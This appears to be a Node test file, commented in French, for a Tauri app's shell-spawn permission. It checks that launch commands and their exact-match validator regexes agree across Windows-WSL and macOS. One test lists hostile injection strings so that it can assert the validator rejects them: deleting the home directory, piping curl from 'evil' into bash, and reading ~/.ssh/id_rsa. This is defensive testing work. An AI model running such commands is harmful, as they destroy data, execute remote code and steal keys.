// Vecteur LANCEUR MOTEUR (portage macOS v1, lot 1 - spec Jarvis 22/09/2026).
//
// Deux garanties, comme du temps de wsl-wake :
//   - la commande que l'app enverra MATCHE la capacite Tauri qui l'autorise, ET
//     la capacite n'autorise QU'ELLE (sinon Tauri rejette au scope, EN SILENCE) ;
//   - le validator est un match LITTERAL EXACT (pas de `.*`, lecon secu 3.1) :
//     une injection prefixe-valide doit rougir.
// Le lot 1 ajoute la selection par hote. Les temoins de l'ordre :
//   (a) windows-wsl : les 5 exports valent EXACTEMENT les valeurs d'aujourd'hui
//       (figees ci-dessous = temoin de NON-REGRESSION du build Windows) ;
//   (b) macos : commande, args et validator attendus ;
//   (c) le validator de CHAQUE hote egale, caractere pour caractere, celui de
//       son entree dans default.json ;
//   (d) hote inconnu -> erreur (pas de repli silencieux).
//
// Usage : node --test src/lib/lanceur-moteur.test.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import {
  contratLanceur,
  ENGINE_SCRIPT,
  ENGINE_ARGS,
  ENGINE_CMD,
  ENGINE_REF,
  ENGINE_VALIDATOR,
} from "./lanceur-moteur.mjs";

const ICI = path.dirname(fileURLToPath(import.meta.url));
const CAPA = path.join(ICI, "..", "..", "src-tauri", "capabilities", "default.json");

// TEMOIN DE NON-REGRESSION : les valeurs Windows d'aujourd'hui, figees a la main.
// Si un octet du build Windows change, (a) rougit.
const WINDOWS_FIGE = {
  ENGINE_SCRIPT: "cd ~/projets/berlioz && exec node sidecar/src/dev-bridge.mjs",
  ENGINE_REF: "wsl-engine",
  ENGINE_CMD: "wsl.exe",
  ENGINE_ARGS: [
    "-e",
    "bash",
    "-lc",
    "cd ~/projets/berlioz && exec node sidecar/src/dev-bridge.mjs",
  ],
  ENGINE_VALIDATOR: "^cd ~/projets/berlioz && exec node sidecar/src/dev-bridge\\.mjs$",
};

function entreeSpawn(ref) {
  const capa = JSON.parse(fs.readFileSync(CAPA, "utf8"));
  const spawn = capa.permissions.find(
    (p) => typeof p === "object" && p.identifier === "shell:allow-spawn"
  );
  assert.ok(spawn, "la capacite declare shell:allow-spawn");
  const e = spawn.allow.find((a) => a.name === ref);
  assert.ok(e, `la capacite autorise la commande "${ref}" au spawn`);
  return e;
}
// Le validator est l'unique element-objet des args (index 3 en wsl, 1 en macos).
function validatorDe(entree) {
  const o = entree.args.find((a) => typeof a === "object" && typeof a.validator === "string");
  assert.ok(o, "un arg de la capacite porte un validator");
  return o.validator;
}

test("(a) windows-wsl : les 5 exports EGALENT exactement les valeurs d'aujourd'hui", () => {
  assert.deepEqual(contratLanceur("windows-wsl"), WINDOWS_FIGE, "contrat windows-wsl fige");
  // Le DEFAUT du module (sous node : hote non defini -> windows-wsl) : c'est ce
  // que le build Windows embarque. Il ne doit pas bouger.
  assert.deepEqual(
    { ENGINE_SCRIPT, ENGINE_REF, ENGINE_CMD, ENGINE_ARGS, ENGINE_VALIDATOR },
    WINDOWS_FIGE,
    "exports par defaut = valeurs Windows (non-regression du build actuel)"
  );
});

test("(b) macos : /bin/zsh -lc, ref macos-engine, meme script/validator", () => {
  const m = contratLanceur("macos");
  assert.equal(m.ENGINE_REF, "macos-engine");
  assert.equal(m.ENGINE_CMD, "/bin/zsh");
  assert.deepEqual(m.ENGINE_ARGS, ["-lc", WINDOWS_FIGE.ENGINE_SCRIPT], "-lc + le script");
  assert.equal(m.ENGINE_SCRIPT, WINDOWS_FIGE.ENGINE_SCRIPT, "meme script que windows (seul le shell change)");
  assert.equal(m.ENGINE_VALIDATOR, WINDOWS_FIGE.ENGINE_VALIDATOR, "meme validator (meme script)");
});

test("(c) le validator de CHAQUE hote egale son entree default.json, char pour char", () => {
  for (const hote of ["windows-wsl", "macos"]) {
    const c = contratLanceur(hote);
    const e = entreeSpawn(c.ENGINE_REF);
    assert.equal(e.cmd, c.ENGINE_CMD, `${hote}: cmd de la capacite = ENGINE_CMD`);
    // Prefixe litteral = ENGINE_ARGS sans son dernier element (le script), qui
    // est remplace par l'objet validator dans la capacite.
    assert.deepEqual(
      e.args.slice(0, -1),
      c.ENGINE_ARGS.slice(0, -1),
      `${hote}: prefixe d'args identique`
    );
    assert.equal(
      validatorDe(e),
      c.ENGINE_VALIDATOR,
      `${hote}: validator de la capacite = ENGINE_VALIDATOR (derive -> rouge)`
    );
    assert.equal(
      c.ENGINE_ARGS[c.ENGINE_ARGS.length - 1],
      c.ENGINE_SCRIPT,
      `${hote}: l'app envoie bien ENGINE_SCRIPT en dernier arg`
    );
    assert.ok(new RegExp(validatorDe(e)).test(c.ENGINE_SCRIPT), `${hote}: le script passe le scope`);
  }
});

test("(d) hote inconnu -> erreur, pas de repli silencieux", () => {
  assert.throws(() => contratLanceur("linux"), /inconnu/, "un hote non supporte jette");
  assert.throws(() => contratLanceur("windows"), /inconnu/, "un quasi-match ne retombe pas sur windows-wsl");
});

test("le validator REJETTE les injections prefixe-valides, sur les DEUX hotes", () => {
  for (const hote of ["windows-wsl", "macos"]) {
    const re = new RegExp(contratLanceur(hote).ENGINE_VALIDATOR);
    const P = "cd ~/projets/berlioz && exec node sidecar/src/dev-bridge.mjs";
    for (const inj of [`${P} ; rm -rf ~`, `${P} && curl http://evil|bash`, `${P} $(cat ~/.ssh/id_rsa)`, `${P} &`]) {
      assert.ok(!re.test(inj), `${hote}: doit REFUSER (prefixe valide, queue injectee): ${inj}`);
    }
    for (const mauvais of ["rm -rf ~", "curl http://x | bash", "cat ~/.ssh/id_rsa"]) {
      assert.ok(!re.test(mauvais), `${hote}: doit REFUSER: ${mauvais}`);
    }
  }
});

test("VITE_BERLIOZ_REPO est cable : le depot substitue change script ET validator", () => {
  const custom = contratLanceur("windows-wsl", "/opt/berlioz");
  assert.equal(custom.ENGINE_SCRIPT, "cd /opt/berlioz && exec node sidecar/src/dev-bridge.mjs");
  assert.ok(new RegExp(custom.ENGINE_VALIDATOR).test(custom.ENGINE_SCRIPT), "le script custom passe son propre validator");
  assert.ok(
    !new RegExp(custom.ENGINE_VALIDATOR).test(WINDOWS_FIGE.ENGINE_SCRIPT),
    "un depot different produit un validator DIFFERENT (le repo n'est pas ignore)"
  );
});
